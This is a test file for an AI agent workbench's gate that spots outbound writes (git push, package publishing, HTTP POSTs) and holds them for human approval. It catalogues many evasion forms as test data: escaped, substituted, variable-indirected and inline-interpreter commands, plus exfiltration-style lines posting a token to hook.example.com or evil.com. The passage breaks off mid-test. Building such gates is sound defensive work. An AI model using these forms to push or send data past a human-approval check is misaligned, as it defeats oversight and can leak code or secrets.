import { describe, expect, test } from "bun:test"
import { readFileSync } from "node:fs"
import { dirname, join } from "node:path"
import { fileURLToPath } from "node:url"
import { detectOutwardWrite, detectSandboxRun, classifyPermission, classifyQuestionReply, enginePermissionConfig, resolveBashEffect } from "../wb-agent-lib.mjs"

// 对应 GitHub issue #9/#10:外发写既要在事件侧被认出来,也要在引擎侧真的会被拦下来问
const ROOT = dirname(dirname(fileURLToPath(import.meta.url)))
const ow = (text) => detectOutwardWrite({ patterns: [text] })

describe("绕过写法也要命中(issue #10:黑名单正则曾被全局选项绕过)", () => {
  test("git 全局选项变体", () => {
    for (const t of [
      "git push origin main",
      "git -C /repo push origin main",
      "git -c user.name=x push",
      "git --git-dir=/repo/.git push",
      "git --no-pager push -u origin HEAD",
      "cd /repo && git push",
      "git -C repo push --force-with-lease",
    ]) expect(ow(t).outward, t).toBe(true)
  })
  test("gh 带 --repo/-R 的变体", () => {
    for (const t of [
      "gh issue create --title 反馈",
      "gh --repo owner/x issue create --title 反馈",
      "gh -R owner/x pr create --base main",
      "gh api repos/x/y/issues -X POST",
      "cd repo && gh release create v1.0.0",
    ]) expect(ow(t).outward, t).toBe(true)
  })
  test("内联脚本往外发 POST", () => {
    for (const t of [
      'python -c "import requests;requests.post(\'https://hook.example.com/x\')"',
      'node -e "fetch(\'https://api.example.com/x\',{method:\'POST\'})"',
      'pwsh -Command "Invoke-RestMethod -Uri https://api.example.com/x -Method Post"',
    ]) expect(ow(t).outward, t).toBe(true)
  })
  test("只读与本机自检仍然放行", () => {
    for (const t of [
      "git status", "git log --oneline", "git diff", "git commit -m x", "git -C repo status",
      "gh issue list", "gh pr view 4", "gh -R owner/x pr list", "gh run watch 12",
      "curl -s https://api.github.com/repos/x/y/releases/latest",
      "curl -X POST http://127.0.0.1:5199/api/ui",
      "git clone https://github.com/x/y.git",
      "python tools/static_check.py",
    ]) expect(ow(t).outward, t).toBe(false)
  })
})

describe("引擎权限配置与判定同源(issue #10:整段 allow 会让 permission.asked 永不发出)", () => {
  const cfg = enginePermissionConfig()
  test("bash 是模式表而不是整段 allow,通配为 ask(一律先问工坊)", () => {
    expect(typeof cfg.bash).toBe("object")
    expect(cfg.bash["*"]).toBe("ask")
  })
  test("外发写形态被设成 ask", () => {
    for (const k of ["git push*", "*git push*", "git -C * push*", "gh *", "npm publish*", "docker push*", "*curl *--data*", "*scp *", "*twine upload*"]) {
      expect(cfg.bash[k], k).toBe("ask")
    }
  })
  test("外发询问规则排在最后(引擎取最后命中,后面的 allow 会盖掉前面的 ask)", () => {
    const keys = Object.keys(cfg.bash)
    const askIdx = keys.map((k, i) => [k, i] as const).filter(([k]) => cfg.bash[k] === "ask").map(([, i]) => i)
    const allowIdx = keys.map((k, i) => [k, i] as const).filter(([k]) => cfg.bash[k] === "allow" && k !== "*").map(([, i]) => i)
    // 这里必须是 max:要的是「最靠后的那条 allow 回放行」也不能盖过任何 ask。
    // 用 min 的话只要第一个 ask 在开头就能骗过断言,后面混进回放行也照样绿。
    expect(allowIdx.length).toBe(0)
    expect(Math.max(...askIdx)).toBeGreaterThan(0)
  })
  test("ask 规则数够多(覆盖 git/gh/发布/镜像/HTTP/内联脚本)", () => {
    const asks = Object.entries(cfg.bash).filter(([, v]) => v === "ask").length
    expect(asks).toBeGreaterThanOrEqual(25)
  })
  test("复合命令必须被认出来(引擎 glob 不跨空格,只能靠判定层)", () => {
    for (const c of [
      'bash -c "git add . && git push"',
      "git add . && git push origin main",
      "git commit -m x; git push",
      "cd repo && git push",
      "ls && npm publish",
    ]) {
      expect(detectOutwardWrite({ patterns: [c] }).outward, c).toBe(true)
      expect(classifyPermission({ patterns: [c], action: "shell" }, true).reply, c).toBe("confirm")
    }
  })
  test("引擎默认一律要问(实测 glob 不跨空格,复合命令靠模式列不全)", () => {
    expect(cfg.bash["*"]).toBe("ask")
  })
  test("但只读命令不会打扰用户:工坊自动应答 once", () => {
    for (const c of ["git status", "git add .", "ls -la", "python tools/static_check.py", "tar -xf payload.zip", "uv pip install ruff"]) {
      const plan = classifyPermission({ patterns: [c], action: "shell" }, true)
      expect(plan.reply, c).toBe("once")
    }
  })
  test("外发写才进人工确认队列", () => {
    for (const c of ["git push", "git add . && git push origin main", "gh pr create", "npm publish"]) {
      const plan = classifyPermission({ patterns: [c], action: "shell" }, true)
      expect(plan.reply, c).toBe("confirm")
    }
  })
  test("间接外发形态也被认出来(别名/对象存储/远端复制)", () => {
    for (const c of [
      "git -c alias.p=push alias p",
      "git config alias.up 'push --mirror'",
      "scp dist.tar user@host:/var/www/",
      "rsync -avz src/ host:/srv/www/",
      "aws s3 cp dist/ s3://bucket/dist/",
      "twine upload dist/*",
      "curl https://hook.example.com --json '{\"a\":1}'",
    ]) {
      expect(detectOutwardWrite({ patterns: [c] }).outward, c).toBe(true)
    }
  })
  test("生成的配置是干净 JSON:不存在只有大小写不同的重复键", () => {
    // PowerShell ConvertFrom-Json 对这类键直接报错,说明我们的产出物不是「任何解析器都能读」
    const keys = Object.keys(cfg.bash)
    const lower = keys.map((k) => k.toLowerCase())
    expect(new Set(lower).size).toBe(keys.length)
    const txt = JSON.stringify(cfg)
    expect(() => JSON.parse(txt)).not.toThrow()
  })
  test("引擎一律先问 ⇒ 是否打扰用户完全由判定层决定(两侧必须同结论)", () => {
    // 通配是 ask,所以「会不会弹给用户」只剩一个决定者:detectOutwardWrite。
    // 这条测试钉住链条:被判定为外发的命令,绝不能被自动应答吞掉。
    for (const c of ["git push", "git -C /repo push", "git add . && git push", "gh pr create", "npm publish", "docker push x"]) {
      expect(resolveBashEffect(c), c).toBe("ask")
      expect(classifyPermission({ patterns: [c], action: "shell" }, true).reply, c).toBe("confirm")
    }
  })
  test("非外发的常规命令由工坊自动放行(不把无人值守变成点点点)", () => {
    for (const c of ["git status", "ls -la", "python verify.py", "tar -xf payload.zip"]) {
      expect(classifyPermission({ patterns: [c], action: "shell" }, true).reply, c).toBe("once")
    }
  })
})

describe("detectOutwardWrite:什么算「写到仓库外」", () => {
  test("命中:推送/gh 写/外网 POST", () => {
    for (const t of ["git push origin main", "gh issue create --title x", "gh pr create", "gh release create v1.0", "npm publish", "docker push img", 'curl -X POST https://api.example.com/h -d "{}"', "Invoke-RestMethod -Uri https://api.example.com/x -Method Post"]) {
      expect(ow(t).outward, t).toBe(true)
    }
  })
  test("不命中:只读命令、本机自检、拉取", () => {
    for (const t of [
      "git status",
      "git log --oneline -5",
      "git diff",
      "git commit -m x",
      "gh issue list",
      "gh pr view 4",
      "gh run watch 123",
      "curl -s https://api.github.com/repos/fengdiehualian/neko-plugin-workshop/releases/latest",
      "curl -X POST http://127.0.0.1:5199/api/ui",
      "npm install",
      "python tools/static_check.py",
      "tar -xf payload.zip",
    ]) {
      expect(ow(t).outward, t).toBe(false)
    }
  })
  test("中文文案要动作+目标同时出现才算(避免误伤「要不要推送提醒」)", () => {
    expect(ow("要不要我把这次改动推送到 GitHub 远端仓库").outward).toBe(true)
    expect(ow("需要我新建一个 issue 吗").outward).toBe(true)
    expect(ow("要不要每天定时推送提醒给你").outward).toBe(false)
    expect(ow("提醒消息推送到手机").outward).toBe(false)
  })
  test("命令藏在其它字段里也能挖到", () => {
    expect(detectOutwardWrite({ input: { command: "git push" } }).outward).toBe(true)
    expect(detectOutwardWrite({ title: "推送 v1.2.63 到 GitHub" }).outward).toBe(true)
  })
})

describe("classifyPermission:外发写必须真人点头", () => {
  test("普通权限照常放行(不新增等待)", () => {
    expect(classifyPermission({ patterns: ["python verify.py"] }, true).reply).toBe("once")
    expect(classifyPermission({ action: "external_directory", patterns: ["读工作区外"] }, true).reply).toBe("always")
  })
  test("外发写:有界面 → 问人;没界面 → 拒绝", () => {
    const p = { patterns: ["git push origin main"] }
    expect(classifyPermission(p, true).reply).toBe("confirm")
    expect(classifyPermission(p, false).reply).toBe("reject")
    expect(classifyPermission(p, false).outward.why).toContain("git push")
  })
})

describe("classifyQuestionReply:外发意图的提问不许自动选第一项", () => {
  const q = (question, options) => ({ questions: [{ question, options: options.map((label) => ({ label })) }] })
  test("普通澄清题仍选第一项(既有行为不回退)", () => {
    const r = classifyQuestionReply(q("提醒间隔用多久?", ["1 小时", "1 天"]), true)
    expect(r.confirm).toBe(false)
    expect(r.answers).toEqual([["1 小时"]])
  })
  test("外发提问:有界面 → 交给用户", () => {
    const r = classifyQuestionReply(q("要不要把这次改动推送到 GitHub?", ["好,推送", "先不推"]), true)
    expect(r.confirm).toBe(true)
    expect(r.outward.outward).toBe(true)
  })
  test("外发提问:没界面时选「先不」而不是第一个「好」", () => {
    const r = classifyQuestionReply(q("要不要把这次改动推送到 GitHub?", ["好,推送", "先不推"]), false)
    expect(r.confirm).toBe(false)
    expect(r.answers).toEqual([["先不推"]])
  })
  test("外发提问:没有明显拒绝项时选最后一项", () => {
    const r = classifyQuestionReply(q("推送到码云仓库吗?", ["推送", "只推 GitHub"]), false)
    expect(r.answers).toEqual([["只推 GitHub"]])
  })
  test("兜底答案永远不为空(应答丢了会把任务挂死)", () => {
    const r = classifyQuestionReply(q("要发布到 GitHub 吗?", []), true)
    expect(r.answers.length).toBe(1)
    expect(Array.isArray(r.answers[0])).toBe(true)
  })
})

// issue #10 复核意见(2026-11-16)剩下的三个洞,逐条钉住:
// 1) 判定层的 HTTP 写入正则(当时叫 HTTP_WRITE_RE,现已拆成 HTTP_SHORT_WRITE_RE / HTTP_LONG_WRITE_RE 等)缺 `curl -d` 短写
//    与 `wget --post-*` —— 引擎会问,但判定说「非外发」就自动回 once,没人拦
// 2) SEGMENT_SPLIT 不拆单个 `&` —— `git status & git push` 被整段判成非外发
// 3) `python deploy.py` 这类「脚本内部再外发」要至少按脚本名兜一层
describe("判定层的漏口(issue #10 复核第二轮)", () => {
  test("curl 短写 -d / wget POST:不带 -X 也算外发", () => {
    for (const t of [
      `curl https://hooks.example.com/notify -d '{"a":1}'`,
      "curl -d 'x=1' https://api.example.com/v1/ingest",
      "curl --data x=1 https://api.example.com/v1/ingest",
      "wget --post-data='k=v' https://api.example.com/p",
      "wget --post-file=payload.json https://api.example.com/p",
      "wget --content-post=body.bin https://api.example.com/p",
    ]) expect(ow(t).outward, "应判外发:" + t).toBe(true)
  })
  test("单个 & 分隔的复合命令也要拆开判", () => {
    for (const t of [
      "git status & git push origin main",
      "npm run build & npm publish",
      "tar -czf x.tgz . & curl -T x.tgz https://files.example.com/u",
    ]) expect(ow(t).outward, "应判外发:" + t).toBe(true)
  })
  test("重定向与本地地址不许被误判成分隔/外发", () => {
    for (const t of [
      "python tools/static_check.py > out.log 2>&1",
      "bun test 2>&1 | tail -20",
      "echo a &> /dev/null",
      "curl -s http://127.0.0.1:9/v1/models",
      "git config user.name x && git add .",
    ]) expect(ow(t).outward, "不该弹窗:" + t).toBe(false)
  })
  test("按脚本名兜住「脚本内部再外发」", () => {
    for (const t of ["python deploy.py", "bash scripts/publish.sh", "node tools/release.js", "python build\\upload_plugin.py"]) {
      expect(ow(t).outward, "应判外发:" + t).toBe(true)
    }
    // 反面:日常工具脚本不许弹窗(否则门禁会变成把人问死)
    for (const t of ["python tools/static_check.py", "node tools/check-page.mjs", "node workbench/collect_notices.cjs"]) {
      expect(ow(t).outward, "不该弹窗:" + t).toBe(false)
    }
  })
  test("新加的判定形态在引擎规则表里也必须至少是 ask(两侧同源)", () => {
    for (const t of [
      "curl https://hooks.example.com/notify -d '{\"a\":1}'",
      "wget --post-data='k=v' https://api.example.com/p",
      "git status & git push origin main",
      "python deploy.py",
    ]) expect(resolveBashEffect(t), "引擎不该直接 allow:" + t).not.toBe("allow")
  })
  test("启动自愈要盯住通配 ask 这个不变量(不能只比规则条数)", () => {
    // wb-studio.mjs 是服务端脚本、起进程就有副作用,单测里不能 import,只能按源码断言。
    // 这里钉的是:upgradeEnginePermission 的 stale 条件必须包含 `bash["*"] !== "ask"`——
    // 只比条数的旧写法会让「条数够多但通配仍是 allow」的配置永远不升级(issue #10 复核第二轮第 3 条)。
    const src = readFileSync(join(ROOT, "wb-studio.mjs"), "utf8")
    const i = src.indexOf("function upgradeEnginePermission")
    expect(i, "upgradeEnginePermission 不见了").toBeGreaterThanOrEqual(0)
    const body = src.slice(i, i + 1600)
    expect(body, "stale 判据里没有通配 ask 检查,老配置会永不升级").toMatch(/bash\["\*"\][^]{0,40}!==\s*"ask"/)
  })
})

// issue #26 复核:命令替换体($(git push) 的内层)与「括号/编号包裹」文本形态只有实现没有测试,
// 这里逐条钉住。断言不止看 outward 布尔,还钉 why 里的路径标记——
// 「藏在命令替换里」/「括号/编号包裹形态」——保证走的是 #26 那两条新路径,
// 而不是碰巧被别的规则误打误撞命中(那样实现一回归标记就没了,测试会红)。
// 所有期望值均与本机探针实测对齐(2026-11-28,bun 探针逐条输出 BLOCK/ALLOW)。
describe("issue #26:藏在命令替换/括号包裹里的外发写", () => {
  test("命令替换体 $():内层推送要拦,且走「藏在命令替换里」路径", () => {
    // 这些形态整串判不出:子命令 token(`push)`)被右括号连吃、或被反引号连吃,
    // 只有替换体提取这条 #26 路径能拦——所以 why 里必须带「藏在命令替换里」标记。
    for (const t of [
      "echo $(git push)",                    // 报告原例:曾整串判不出被自动回 once
      "X=$(git push) && echo done",          // 赋值体同样会被 shell 执行
      "echo $(echo $(git push))",            // 嵌套 $():至少解出最内层
      "echo $(git -C repo push)",            // 带全局选项的替换体
    ]) {
      const r = ow(t)
      expect(r.outward, "应拦:" + t).toBe(true)
      expect(r.why, "应走命令替换体路径:" + t).toContain("藏在命令替换里")
    }
  })
  test("反引号替换体:内层推送同样要拦(与 $() 同一条路径)", () => {
    const r = ow("echo `git push`")
    expect(r.outward).toBe(true)
    expect(r.why).toContain("藏在命令替换里")
  })
  test("替换体里 gh/npm/send-email:同样拦(整串层各自规则先命中,不钉路径)", () => {
    // 这些不带「藏在命令替换里」标记——整串判定先拦住(push 后还有参数、
    // 或 gh/npm 规则本来就是全句正则)。替换体路径是兜底不是唯一 catcher,
    // 只断言「拦」,不把两层判定的先后顺序钉死成实现细节。
    for (const t of [
      "echo $(git push origin main)",
      "echo $(gh release create v1.0.0)",
      "echo $(npm publish)",
      "V=$(git send-email --to=x@y.com)",
    ]) expect(ow(t).outward, "应拦:" + t).toBe(true)
  })
  test("命令替换体里只读命令:不拦(门禁不能把人问死)", () => {
    for (const t of [
      "echo $(git status)",
      "X=$(git log --oneline) && echo done",
      "echo `git status`",
      "echo $(echo $(git pull))",
    ]) expect(ow(t).outward, "不该弹窗:" + t).toBe(false)
  })
  test("括号/编号包裹形态:#26 (git push) 要拦,且走「括号/编号包裹」路径", () => {
    for (const t of [
      "#26 (git push)",              // 报告原例:多半是 commit 消息/注释,但宁可多问一次
      "(git push)",
      "回复 (git push) 好了",
      "#26 (git send-email)",
      'echo "(git push)"',            // 引号也拦:注释说「不假装能分辨」,这是刻意的保守面
    ]) {
      const r = ow(t)
      expect(r.outward, "应拦:" + t).toBe(true)
      expect(r.why, "应走括号包裹路径:" + t).toContain("括号/编号包裹形态")
    }
  })
  test("括号里是只读命令 / 纯编号文本:不拦", () => {
    for (const t of [
      "#26 (git pull)",
      "(git status)",
      "echo '#26'",
      "git pull",
      "git status",
    ]) expect(ow(t).outward, "不该弹窗:" + t).toBe(false)
  })
  test("两类形态都必须进人工确认队列,没界面时拒绝(与其它外发写同一待遇)", () => {
    for (const t of ["echo $(git push)", "#26 (git push)"]) {
      expect(classifyPermission({ patterns: [t], action: "shell" }, true).reply, t).toBe("confirm")
      expect(classifyPermission({ patterns: [t], action: "shell" }, false).reply, t).toBe("reject")
    }
  })
  test("引擎侧同样不放行(两侧同源:resolveBashEffect 不为 allow)", () => {
    for (const t of [
      "echo $(git push)",
      "X=$(git push) && echo done",
      "echo `git push`",
      "echo $(echo $(git push))",
      "#26 (git push)",
      "(git push origin main)",
      "echo $(gh release create v1.0.0)",
      "echo $(npm publish)",
      "V=$(git send-email --to=x@y.com)",
    ]) expect(resolveBashEffect(t), "引擎不该直接 allow:" + t).not.toBe("allow")
  })
})

// issue #26 第三轮(2026-12-06 复核):issue 原文点名的「单个 & 绕过」「$() 与反引号」已修,同一个根因(子命令取错)
// 下还留着一批写法,取错就判成非外发、自动回 once。这里逐条钉住:应拦的每一条同时断言三件事
// (detectOutwardWrite 认得出、有界面进确认队列、没界面拒绝),不该弹的每一条同时断言两件事
// (detectOutwardWrite 不认、有界面自动回 once)——只断言一边的话,判定层和应答层哪一边脱钩了都看不出来。
// 期望值不靠推演:mustAsk / mustPass 两份名单逐条拿改动前后的两份 wb-agent-lib.mjs 跑过探针,新实现的结论与名单全部一致。
// 写法本身拿真的 shell 实试过的只有这几种:cmd 的 `&>nul`、`& >nul`、`2> &1`、以 `>&2` 开头的一行、行尾的 `^`、`g^it p^ush`,
// PowerShell 5.1 的 `2>&1`、`> &`、`&>`。本机没有 bash,涉及 bash 的写法是按它的语法写的,没有实跑。
describe("issue #26:子命令取错留下的绕过(重定向 / .exe 与引号 / 括号 / & 后接重定向 / 续行)", () => {
  const mustAsk = (list: string[]) => {
    for (const t of list) {
      expect(ow(t).outward, "应判外发:" + t).toBe(true)
      expect(classifyPermission({ patterns: [t], action: "shell" }, true).reply, "有界面应进确认队列:" + t).toBe("confirm")
      expect(classifyPermission({ patterns: [t], action: "shell" }, false).reply, "没界面应拒绝:" + t).toBe("reject")
      expect(resolveBashEffect(t), "引擎不该直接 allow:" + t).not.toBe("allow")
    }
  }
  const mustPass = (list: string[]) => {
    for (const t of list) {
      expect(ow(t).outward, "不该弹窗:" + t).toBe(false)
      expect(classifyPermission({ patterns: [t], action: "shell" }, true).reply, "有界面应自动放行:" + t).toBe("once")
    }
  }

  test("重定向符粘在子命令上(以前取到的是 push>out.log、2>nul)", () => {
    mustAsk([
      "git push>out.log", "git push>>out.log", "git push>nul 2>&1", "git push<in.txt",
      "git 2>nul push", "git 2> nul push", "git 2>&1 push", "git > out.log push", "git >out.log push",
    ])
    mustPass(["git status > out.log", "git status >out.log 2>&1", "git status 2>&1 | tail -5", "git log -5 2>&1 | head",
      "git status 2>nul", "git status > out.log 2>&1 & git log"])
  })
  test("程序名带 .exe 或引号(以前 \\bgit\\b 命中的是 git.exe 里的 git,或者一个词都取不到)", () => {
    mustAsk([
      "git.exe push origin main",
      "\"C:\\Program Files\\Git\\cmd\\git.exe\" push",
      "\"git\" push", "& \"git\" push", "'git' push",
      "cmd /c \"git\" \"push\"",
      "C:\\Git\\cmd\\git.exe push",
      "GIT.EXE PUSH",                              // cmd 不分大小写
    ])
    // 紧跟在 git 后面的不是子命令、只是文本:ssh 的 user@host、远端地址里的 git@、文档里的 `.git`
    mustPass(["git.exe status", "& \"C:\\Program Files\\Git\\cmd\\git.exe\" status", "\"git\" status",
      "ssh -T git@github.com", "git remote add origin git@gitee.com:owner/x.git",
      "type .git\\config", "cat .git/config", "type .gitignore"])
  })
  test("括号包裹:括号里是带全局参数的 git push,或者括号粘在 gh 的动词上", () => {
    mustAsk([
      "(git -C repo push)", "(git push)", "(git push) | Out-Null", "((git push))",
      "git status & (git --git-dir=x push)", "git status & (gh pr create)",
      "(gh api repos/x/y/issues -X POST)", "(gh pr create)",
    ])
    // 以前 (gh pr list) 的动词取成 list),被当成「不是只读动词」而弹窗
    mustPass(["(git status)", "(git status) > out.log", "(gh pr list)", "(gh pr view 4)", "(gh issue list) > prs.txt", "((gh pr list))"])
  })
  test("& 后面接重定向:分隔符不许被重定向遮罩吃掉", () => {
    mustAsk([
      "git status & >nul git push",               // `& >` 以前被整段遮掉
      "git status &>nul git push",                // cmd 里 &> 就是分隔符加 >nul(实测 echo a &>nul echo b 只打印 a)
      "git status &>nul 2>&1 git push",
      "git status 2\n>&2 git push",               // 遮罩以前能跨行,把换行一起吃掉(实测 cmd 里第二行照常执行)
      "git status 2\r\n>&2 git push",
      "git status 2\n>>&2 git push",
    ])
    mustPass([
      "echo a &> /dev/null", "git status &> out.log", "git status &> /dev/null", "git status &>nul",
      "git status &>NUL 2>&1", "git fetch &> fetch.log", "git status &>out.log & git log",
      "npm test &> out.log", "python x.py &> x.log 2>&1", "bun test 2>&1 | tail -20",
      "git status & git log", "git status 2\n>&2 git log",
    ])
  })
  test("续行把程序名和子命令拆在两行(cmd 的 ^、bash 的 \\、PowerShell 的反引号)", () => {
    mustAsk([
      "git ^\r\npush", "git ^\npush", "git ^\r\n  push origin main", "git -C repo ^\r\npush",
      "git \\\npush", "git \\\r\npush",
      "git `\r\npush", "git `\npush",
      "git p^\r\nush", "git pu\\\nsh",                // 续行符落在子命令的字母中间
      "docker ^\npush", "docker \\\r\npush",          // 别的程序的规则同样吃续行
    ])
    // 行尾恰好是反斜杠的两条命令(Windows 路径)接上以后仍然不是外发
    mustPass(["cd C:\\repos\\x\\\r\ngit status", "set X=C:\\x\\git\\\r\ngit status", "Write-Output \"a`tb\"",
      "npm ^\r\nrun build", "docker ^\r\nps", "git -C repo ^\r\nstatus"])
  })
  test("同一个根因的另外几种写法(复核清单之外,逐条实测后一并取准)", () => {
    mustAsk([
      "git pus",                                   // git 认的唯一前缀缩写
      "git send-em",
      "git lfs push",
      "g^it p^ush", "git ^push",                   // cmd 的 ^ 转义(实测 echo g^it p^ush 打印 git push)
      "g`it p`ush",                                // PowerShell 的反引号转义
      "echo `git add . && git push`",              // 替换体里的复合命令以前只按整串判
      "X=$(git status; git push)",
    ])
    mustPass([
      "git diff HEAD^", "git reset --hard HEAD^", "git show HEAD^^^", "git log --grep=\"^fix\" -5",
      "grep \"^+\" file.txt", "echo `git status`", "X=$(git status; git log)",
      "git commit -m \"see docs for $(git status) output\"",
    ])
  })
  test("宁可多问:引号里的说明文字提到带推送的复合命令,分不清语境,照旧拦(与 echo \"(git push)\" 同一个取舍)", () => {
    mustAsk(["git commit -m \"fix: gate `git add . && git push`\""])
  })
  test("复核清单点名的两条反例:git rm --cached(只动索引)与删单个文件,不是外发", () => {
    mustPass(["git rm -r --cached .", "Remove-Item x.txt"])
  })
})

describe("issue #26:HTTP 写入判定的缺口与误伤", () => {
  const mustAsk = (list: string[]) => {
    for (const t of list) {
      expect(ow(t).outward, "应判外发:" + t).toBe(true)
      expect(classifyPermission({ patterns: [t], action: "shell" }, true).reply, "有界面应进确认队列:" + t).toBe("confirm")
      expect(classifyPermission({ patterns: [t], action: "shell" }, false).reply, "没界面应拒绝:" + t).toBe("reject")
    }
  }
  const mustPass = (list: string[]) => {
    for (const t of list) {
      expect(ow(t).outward, "不该弹窗:" + t).toBe(false)
      expect(classifyPermission({ patterns: [t], action: "shell" }, true).reply, "有界面应自动放行:" + t).toBe("once")
    }
  }
  test("以前认不出的写法:值粘在短选项后面、合写的短选项、--request、wget 的 --body-*、带引号的 -Method、irm", () => {
    mustAsk([
      "curl -dk=1 https://api.example.com/x", "curl -Ff=@a https://api.example.com/x", "curl -Ta https://api.example.com/x",
      "curl -sd \"a=b\" https://api.example.com/x", "curl -fsSLd 'a=b' https://api.example.com/x",
      "curl --request POST https://api.example.com/x", "curl --request=PATCH https://api.example.com/x",
      "wget --body-data=k=v https://api.example.com/x", "wget --body-file=p.json https://api.example.com/x",
      "wget --method=PUT https://api.example.com/x",
      "Invoke-RestMethod -Method 'Post' -Uri https://api.example.com/x",
      "Invoke-RestMethod -Uri https://api.example.com/x -Method Put",
      "irm -Method Post -Uri https://api.example.com/x",
      "irm -Me Post https://api.example.com/x",     // PowerShell 的参数名可以缩写
      "Invoke-WebRequest -Uri https://api.example.com/x -Method Delete",
    ])
  })
  test("指定方法的选项后面只放行只读动词:清单外的 LOCK、MKCOL 也按写请求", () => {
    mustAsk(["curl -X LOCK https://api.example.com/x", "curl -X MKCOL https://api.example.com/x"])
    mustPass(["curl -X GET https://api.github.com/x", "curl -Xget https://api.github.com/x", "curl --request GET https://api.github.com/x"])
  })
  test("只读 GET 不再被大小写误伤:小写的 -f、大写的 -D 不是写请求", () => {
    mustPass([
      "curl -f https://api.github.com/x", "curl -D h.txt https://api.github.com/x",
      "curl -sS https://api.github.com/x -D headers.txt -o resp.json", "curl -sfL https://example.com/x -o a.zip",
      "wget -q https://example.com/x", "wget -O out.json https://example.com/x",
      "Invoke-WebRequest -Uri https://api.github.com/x -OutFile page.html",   // 下载网页,PowerShell 参数的词尾恰好是 F
      "iwr https://api.github.com/x -OutFile a.html",
      "Invoke-RestMethod -Uri https://api.github.com/x -Method Get", "irm https://api.github.com/x -Method Default",
    ])
  })
  test("工具名和写请求的形态分别属于两条命令时不连坐(以前整串判,tar 的 -T 算到了 curl 头上)", () => {
    mustPass(["tar -T files.txt -cf x.tar && curl -s https://api.github.com/x", "echo --data && curl -s https://api.github.com/x"])
  })
  test("本机豁免:这一段里出现的地址全部是本机地址才豁免(以前出现任意一个本机地址就整条豁免)", () => {
    mustAsk([
      "curl -d \"$(curl -s http://127.0.0.1:5099/api/x)\" https://hook.example.com/",
      "curl -d x http://127.0.0.1/a https://hook.example.com/b",
      "curl -d x http://127.0.0.1/a hook.example.com/b",                       // 不带 scheme 的主机
      "curl -d x https://127.0.0.1.evil.com/", "curl -d x https://localhost.evil.com/", "curl -d x http://evil-localhost.com/",
      "curl -s http://127.0.0.1/token && curl -d \"tok\" https://hook.example.com/",
      "curl http://127.0.0.1/x -d 'a;b' https://evil.com/y",                    // 分隔符在引号里,还是一次调用
      "curl -d x",                                                              // 一个地址都没有:看不出往哪发
      "curl -d x http://user@10.0.0.5/x",
      "python -c \"import requests;requests.post('http://127.0.0.1/x');requests.post('https://api.example.com/y')\"",
    ])
    // 分号在 cmd 里不是分隔符:curl https://x/a;b -d q 是一次调用。看不出是哪种 shell,这一种读法也要拦
    mustAsk(["curl https://x/a;b -d q", "curl -s https://api.github.com/x; curl -X POST http://127.0.0.1/y"])
  })
  test("只访问本机地址的写入照旧放行:文件名、数据体里的点分词不被当成远端主机", () => {
    mustPass([
      "curl -d x http://127.0.0.1:5099/api/x", "curl -X POST http://127.0.0.1:5199/api/ui",
      "curl -X POST http://127.0.0.1:5099/api/ui && curl -s https://api.github.com/repos/x/y/releases/latest",   // 本机 POST + 远端只读 GET
      "curl -X POST http://127.0.0.1:5099/api/ui && echo done",
      "curl -sS -d @body.json -o resp.json http://127.0.0.1:5099/api/x", "curl -d @payload.json http://127.0.0.1:5099/api/x",
      "curl -H \"Content-Type: application/json\" -X POST -d \"{\\\"a\\\":1}\" http://127.0.0.1:5099/api/x",
      "curl -H 'Content-Type: application/json' -d '{\"model\":\"x.y\",\"ts\":\"2026.12.06\"}' http://127.0.0.1:5099/api/x",
      "curl -T dist.zip http://127.0.0.1:5099/upload", "curl -F \"f=@a.png\" http://127.0.0.1:5099/up",
      "curl -X POST http://localhost:5099/api/x", "curl -X POST http://[::1]:5099/api/x",
      "curl -d x http://10.0.0.5:5099/api/x", "curl -d x http://192.168.1.5/api/x",
      "curl -d x 127.0.0.1:5099/api/x", "curl -d x localhost:5099/api/x",
      "curl -X POST -d \"a;b\" -d \"c&d\" http://127.0.0.1:5099/x",
      "curl -d '{\"a\":1,\"b\":[1,2]}' http://127.0.0.1:5099/x", "curl -d \"$(date)\" http://127.0.0.1:5099/x",
      "Invoke-RestMethod -InFile body.json -Uri http://127.0.0.1:5099/x -Method Post",
      "irm http://127.0.0.1:5099/x -Method Post -InFile .\\body.json",
      "wget --post-file payload.json http://127.0.0.1:5099/x",
      "python -c \"import requests;requests.post('http://127.0.0.1/x')\" && curl -s https://api.github.com/y",
    ])
  })
  test("判定走的是本机豁免,不是碰巧没认出写请求:本机那几条换成远端地址都要拦", () => {
    for (const t of ["curl -sS -d @body.json -o resp.json https://api.example.com/api/x", "curl -T dist.zip https://files.example.com/upload"]) {
      expect(ow(t).outward, "应判外发:" + t).toBe(true)
    }
  })
})

describe("issue #26:变量间接与解释器内联", () => {
  const mustAsk = (list: string[]) => {
    for (const t of list) {
      expect(ow(t).outward, "应判外发:" + t).toBe(true)
      expect(classifyPermission({ patterns: [t], action: "shell" }, true).reply, "有界面应进确认队列:" + t).toBe("confirm")
      expect(classifyPermission({ patterns: [t], action: "shell" }, false).reply, "没界面应拒绝:" + t).toBe("reject")
    }
  }
  const mustPass = (list: string[]) => {
    for (const t of list) {
      expect(ow(t).outward, "不该弹窗:" + t).toBe(false)
      expect(classifyPermission({ patterns: [t], action: "shell" }, true).reply, "有界面应自动放行:" + t).toBe("once")
    }
  }
  test("git / gh 的子命令是变量或间接取值:执行前看不出是不是推送,一律询问", () => {
    mustAsk([
      "set X=push\r\ngit %X%", "$x='push'; git $x",
      "git %X%", "git !X!", "git $args", "git \"$@\"", "git @args", "git ${sub}",
      "git `echo push`", "git $(echo push)",
      "gh $x",
    ])
    mustPass(["git commit -m $msg", "git -C $repo status", "git -c %X%=1 status", "git -C %REPO% log", "git log $args"])
  })
  test("变量里存着 git / gh,再拿变量去起命令", () => {
    mustAsk([
      "set G=git\r\n%G% push", "set \"G=git.exe\"\r\n%G% push",
      "$g = 'git'; & $g push", "$g = \"git.exe\"; & $g push", "g=git; $g push",
      "$env:GIT = 'git'\r\n& $env:GIT push",
    ])
    // 只是打印变量、或者在赋值自己那一行里引用,不算
    mustPass(["echo $x", "set X=push\r\necho %X%", "set G=git\r\necho %G%", "set G=git", "$g = 'git'",
      "set PATH=C:\\tools\\git;%PATH%\r\ngit status"])
  })
  test("解释器内联代码里起子进程:子命令要运行时才拼得出来,一律询问", () => {
    mustAsk([
      "node -e \"require('child_process').execSync('git push')\"",
      "node -e \"require('child_process').execFileSync('git', ['push'])\"",
      "node -e \"require('child_process').spawnSync('git', ['push'])\"",
      "python -c \"import subprocess; subprocess.run(['git', 'push'])\"",
      "py -c \"import subprocess; subprocess.run(['git', 'push'])\"",
      "python -c \"import os; os.system('git push')\"",
    ])
